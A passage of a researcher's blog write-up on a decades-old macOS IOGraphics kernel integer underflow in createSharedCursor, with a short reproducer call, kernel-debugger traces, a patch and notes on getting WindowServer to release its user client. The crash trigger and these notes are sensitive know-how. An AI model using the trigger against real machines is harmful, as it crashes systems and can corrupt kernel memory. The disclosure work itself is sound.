0xffffffb47ac6ffa0 : 0xffffff8011582dd6 mach_kernel : _hndl_mach_scall64 + 0x16
      Kernel Extensions in backtrace:
         com.apple.iokit.IOGraphicsFamily(598.0)[BEA504A3-650F-3015-99A5-D8E1801AE95D]@0xffffff7fa68bc000->0xffffff7fa68eafff
            dependency: com.apple.iokit.IOPCIFamily(2.9)[7EAD85CE-638E-3217-A14D-09DF66BA8265]@0xffffff80139fa000->0xffffff8013a2cfff

```

Looking at the reproducer the fuzzer found, it’s pretty clear what’s going on here:

```
IOConnectCallMethod(
    conn, IOFramebufferCreateSharedCursor,
    (const uint64_t[]){ 0, 1, 1 }, 3,
    NULL, 0, NULL, 0, NULL, 0
);

```

We’re calling `createSharedCursor` with the smallest allowed input size. If we take another look at the code that [computes the sharedCursor size](https://github.com/apple-oss-distributions/IOGraphics/blob/IOGraphics-599/IOGraphicsFamily/IOFramebuffer.cpp#L3824):

```
size = sizeof( StdFBShmem_t)
           + maxImageSize
           + max(maxImageSize, maxWaitImageSize)
           + ((numCursorFrames - 1) * maxWaitImageSize);

```

We can see that `size` is based on `numCursorFrames - 1`. While there is input validation to ensure `numCursorFrames` isn’t [too big](https://github.com/apple-oss-distributions/IOGraphics/blob/IOGraphics-599/IOGraphicsFamily/IOFramebuffer.cpp#L3773), there are no checks that it isn’t zero. If `numCursorFrames` is zero, `numCursorFrames - 1` is an integer underflow, which turns `size` into a ridiculously huge value.

We can see this with a kernel debugger. First, a few breakpoints:

```
(lldb) b panic
Breakpoint 1: where = kernel`panic + 94 at debug.c:1116:2, address = 0xffffff8011dd4915
(lldb) b IOFramebuffer::createSharedCursor
Breakpoint 2: where = IOGraphicsFamily`IOFramebuffer::createSharedCursor(int, int, int) + 29 at IOFramebuffer.cpp:3816:5, address = 0xffffff7fa68c9f85
(lldb) b IOFramebuffer.cpp:3908
Breakpoint 3: where = IOGraphicsFamily`IOFramebuffer::createSharedCursor(int, int, int) + 683 at IOFramebuffer.cpp:3908:10, address = 0xffffff7fa68ca213
(lldb) b IOFramebuffer.cpp:3843
Breakpoint 4: where = IOGraphicsFamily`IOFramebuffer::createSharedCursor(int, int, int) + 158 at IOFramebuffer.cpp:3843:64, address = 0xffffff7fa68ca006

```

Our first breakpoint is at the entry to `IOFramebuffer::createSharedCursor`. We called it with cursorversion = 3, maxWidth = 1, and maxWaitWidth = 1. That is, we minimized all arguments and ensured that numCursorFrames will be set to zero, which will trigger the underflow.

```
Process 1 stopped
* thread #19, name = '0xffffff9efc096b30', queue = 'cpu-2', stop reason = breakpoint 2.1
    frame #0: 0xffffff7fa68c9f85 IOGraphicsFamily`IOFramebuffer::createSharedCursor(this=0xffffffa3c66d6700, cursorversion=3, maxWidth=1, maxWaitWidth=1) at IOFramebuffer.cpp:3816:5 [opt]
Target 0: (kernel) stopped.
(lldb) bt
* thread #19, name = '0xffffff9efc096b30', queue = 'cpu-2', stop reason = breakpoint 2.1
  * frame #0: 0xffffff7fa68c9f85 IOGraphicsFamily`IOFramebuffer::createSharedCursor(this=0xffffffa3c66d6700, cursorversion=3, maxWidth=1, maxWaitWidth=1) at IOFramebuffer.cpp:3816:5 [opt]
    frame #1: 0xffffff7fa68c9db4 IOGraphicsFamily`IOFramebuffer::extCreateSharedCursor(target=0xffffffa3c66d6700, reference=<unavailable>, args=<unavailable>) at IOFramebuffer.cpp:2623:14 [opt]
    frame #2: 0xffffff7fa68e0fdf IOGraphicsFamily`IOFramebufferUserClient::externalMethod(this=0xffffff9094877c00, selector=0, args=0xffffffb47ac6fa88, dispatch=<unavailable>, target=<unavailable>, reference=<unavailable>) at IOFramebufferUserClient.cpp:372:18 [opt]
    frame #3: 0xffffff8011d3a8d6 kernel`IOUserClient::callExternalMethod(this=0xffffff9094877c00, selector=0, args=0xffffffb47ac6fa88) at IOUserClient.cpp:6440:9 [opt]
    ...
(lldb) c
Process 1 resuming

```

Next, we can see `numCursorFrames` takes on the value 0 and nothing stops us.

```
Process 1 stopped
* thread #19, name = '0xffffff9efc096b30', queue = 'cpu-2', stop reason = breakpoint 4.1
    frame #0: 0xffffff7fa68ca006 IOGraphicsFamily`IOFramebuffer::createSharedCursor(this=0xffffffa3c66d6700, cursorversion=3, maxWidth=1, maxWaitWidth=1) at IOFramebuffer.cpp:3843:64 [opt]
Target 0: (kernel) stopped.

(lldb) p/x numCursorFrames
(UInt32) 0x00000000

```

Next, we can see that `size` is computed using the underflowed `numCursorFrames - 1` value, resulting in its value being absolutely ridiculous.

```
Process 1 stopped
* thread #19, name = '0xffffff9efc096b30', queue = 'cpu-2', stop reason = breakpoint 3.1
    frame #0: 0xffffff7fa68ca213 IOGraphicsFamily`IOFramebuffer::createSharedCursor(this=0xffffffa3c66d6700, cursorversion=<unavailable>, maxWidth=1, maxWaitWidth=1) at IOFramebuffer.cpp:3908:10 [opt]
Target 0: (kernel) stopped.

(lldb) p/x size
(size_t) 0x00000004000000f4

```

And if we go just a little bit further, we crash with another overflow in `bzero`:

```
Process 1 stopped
* thread #19, name = '0xffffff9efc096b30', queue = 'cpu-2', stop reason = breakpoint 1.1
    frame #0: 0xffffff8011dd4915 kernel`panic(str="Kernel trap at 0x%016llx, type %d=%s, registers:\nCR0: 0x%016llx, CR2: 0x%016llx, CR3: 0x%016llx, CR4: 0x%016llx\nRAX: 0x%016llx, RBX: 0x%016llx, RCX: 0x%016llx, RDX: 0x%016llx\nRSP: 0x%016llx, RBP: 0x%016llx, RSI: 0x%016llx, RDI: 0x%016llx\nR8:  0x%016llx, R9:  0x%016llx, R10: 0x%016llx, R11: 0x%016llx\nR12: 0x%016llx, R13: 0x%016llx, R14: 0x%016llx, R15: 0x%016llx\nRFL: 0x%016llx, RIP: 0x%016llx, CS:  0x%016llx, SS:  0x%016llx\nFault CR2: 0x%016llx, Error code: 0x%016llx, Fault CPU: 0x%x%s%s%s%s, PL: %d, VF: %d\n") at debug.c:1116:2 [opt]
Target 0: (kernel) stopped.
(lldb) bt
* thread #19, name = '0xffffff9efc096b30', queue = 'cpu-2', stop reason = breakpoint 1.1
  * frame #0: 0xffffff8011dd4915 kernel`panic(str="Kernel trap at 0x%016llx, type %d=%s, registers:\nCR0: 0x%016llx, CR2: 0x%016llx, CR3: 0x%016llx, CR4: 0x%016llx\nRAX: 0x%016llx, RBX: 0x%016llx, RCX: 0x%016llx, RDX: 0x%016llx\nRSP: 0x%016llx, RBP: 0x%016llx, RSI: 0x%016llx, RDI: 0x%016llx\nR8:  0x%016llx, R9:  0x%016llx, R10: 0x%016llx, R11: 0x%016llx\nR12: 0x%016llx, R13: 0x%016llx, R14: 0x%016llx, R15: 0x%016llx\nRFL: 0x%016llx, RIP: 0x%016llx, CS:  0x%016llx, SS:  0x%016llx\nFault CR2: 0x%016llx, Error code: 0x%016llx, Fault CPU: 0x%x%s%s%s%s, PL: %d, VF: %d\n") at debug.c:1116:2 [opt]
    frame #1: 0xffffff80117496be kernel`panic_trap(regs=0xffffffb47ac6f8a0, trapname=<unavailable>, pl=<unavailable>, fault_result=<unavailable>) at trap.c:962:2 [opt]
    frame #2: 0xffffff80117493bd kernel`kernel_trap(state=<unavailable>, lo_spp=<unavailable>) at trap.c:906:2 [opt]
    frame #3: 0xffffff8011582971 kernel`trap_from_kernel + 38
    frame #4: 0xffffff8011301106 kernel`__bzero + 6
    frame #5: 0xffffff7fa68ca226 IOGraphicsFamily`IOFramebuffer::createSharedCursor(int, int, int) [inlined] bzero(s=0xffffffd574624000, (null)=18446744073709551615, n=17179869428) at string.h:353:2 [opt]
    frame #6: 0xffffff7fa68ca21a IOGraphicsFamily`IOFramebuffer::createSharedCursor(this=0xffffffa3c66d6700, cursorversion=<unavailable>, maxWidth=1, maxWaitWidth=1) at IOFramebuffer.cpp:3911:5 [opt]
    frame #7: 0xffffff7fa68c9db4 IOGraphicsFamily`IOFramebuffer::extCreateSharedCursor(target=0xffffffa3c66d6700, reference=<unavailable>, args=<unavailable>) at IOFramebuffer.cpp:2623:14 [opt]
    frame #8: 0xffffff7fa68e0fdf IOGraphicsFamily`IOFramebufferUserClient::externalMethod(this=0xffffff9094877c00, selector=0, args=0xffffffb47ac6fa88, dispatch=<unavailable>, target=<unavailable>, reference=<unavailable>) at IOFramebufferUserClient.cpp:372:18 [opt]
    frame #9: 0xffffff8011d3a8d6 kernel`IOUserClient::callExternalMethod(this=0xffffff9094877c00, selector=0, args=0xffffffb47ac6fa88) at IOUserClient.cpp:6440:9 [opt]
    frame #10: 0xffffff8011d3ac4d kernel`is_io_connect_method(connection=<unavailable>, selector=<unavailable>, scalar_input=<unavailable>, scalar_inputCnt=<unavailable>, inband_input=<unavailable>, inband_inputCnt=<unavailable>, ool_input=0, ool_input_size=0, inband_output="", inband_outputCnt=0xffffffa3c79e480c, scalar_output=0xffffffb47ac6fc50, scalar_outputCnt=0xffffffb47ac6fc4c, ool_output=0, ool_output_size=0xffffff95612fdbac) at IOUserClient.cpp:5082:17 [opt]
    frame #11: 0xffffff801170086f kernel`_Xio_connect_method(InHeadP=<unavailable>, InDataP=<unavailable>, InTrailerP=<unavailable>, OutHeadP=0xffffff956239b440, OutDataP=0xffffffa3c79e4800) at device_server.c:9172:19 [opt]
    frame #12: 0xffffff80115c9e90 kernel`ipc_kmsg_send [inlined] ipc_kobject_server_internal(port=<unavailable>, request=0xffffff95612fdb00, replyp=0xffffffb47ac6fd50) at ipc_kobject.c:608:2 [opt]
    frame #13: 0xffffff80115c9b08 kernel`ipc_kmsg_send [inlined] ipc_kobject_server(port=<unavailable>, request=0xffffff95612fdb00, option=MACH64_SEND_MSG | MACH64_RCV_MSG | MACH64_SEND_KOBJECT_CALL | MACH64_POLICY_DEFAULT | MACH64_MACH_MSG2) at ipc_kobject.c:689:8 [opt]
    frame #14: 0xffffff80115c99bc kernel`ipc_kmsg_send(kmsg=0xffffff95612fdb00, options=<unavailable>, send_timeout=0) at ipc_kmsg.c:5341:10 [opt]
    frame #15: 0xffffff80115dd335 kernel`mach_msg_trap_send(send_uctx=0xffffffb47ac6fe60, options=MACH64_SEND_MSG | MACH64_RCV_MSG | MACH64_SEND_KOBJECT_CALL | MACH64_POLICY_DEFAULT | MACH64_MACH_MSG2, msg_timeout=0, priority=<unavailable>) at mach_msg.c:731:7 [opt]
    frame #16: 0xffffff80115dda24 kernel`mach_msg2_trap(args=0xffffffb47ac6ff00) at mach_msg.c:1010:8 [opt]
    frame #17: 0xffffff801172db0a kernel`mach_call_munger64(state=0xffffff9a2d7dea20) at bsd_i386.c:708:11 [opt]
    frame #18: 0xffffff8011582dd6 kernel`hndl_mach_scall64 + 22

(lldb) register read cr2
     cr2 = 0xffffffd574de5000

```

Origin of the Bug
-----------------

This bug has existed in macOS since August 2002 (for 22 years at the time I reported it!). Mac OS X 10.2 introduced this bug with `IOGraphics-40` when `kIOFBTenPtTwoShmemVersion` was created.

Fix
---

Pretty straightforward, just make sure `numCursorFrames` isn’t zero:

```
@@ -3773,6 +3773,9 @@ IOReturn IOFramebuffer::createSharedCursor(
         if (numCursorFrames > kIOFBMaxCursorFrames)
             return (kIOReturnNoMemory);

+        if (0 == numCursorFrames)
+            return (kIOReturnBadArgument);
+
         setProperty(kIOFBWaitCursorFramesKey, (numCursorFrames - 1), 32);
         setProperty(kIOFBWaitCursorPeriodKey, 33333333, 32);    /* 30 fps */
     }


```

Both bugs let an attacker overflow the sharedCursor buffer and write an attacker-controlled number of null bytes past the end of it into whatever else is in memory.

Earlier we assumed the attacker could kill the `WindowServer` process, eg. via `sudo kill`. However, there are other ways to convince `WindowServer` to give up its user client without using `sudo`.

In [`IOHIDeous`](https://blog.siguza.net/IOHIDeous/), [Siguza](https://siguza.net/) presented a few techniques for getting `WindowServer` to give up a different exclusive user client it also owns, such as using `mach_port_extract_right` (requires both SIP off and root), or simply waiting for the computer to restart (doesn’t require any special privileges- no root needed). Those techniques could also work here.

*   Even well studied kernel interfaces with aggressive input checks can hide bugs.
*   20+ year old kernel bugs are still around.
*   Kext fuzzing is not dead (yet).

Nope, this was done by a human (me) back in 2024. It took a while for a fix for these bugs to be made public, and even longer for me to get around to writing this up.

As always, thanks to the Apple Security Research team for their support of researchers!

_Published December 27, 2026 by Joseph Ravichandran_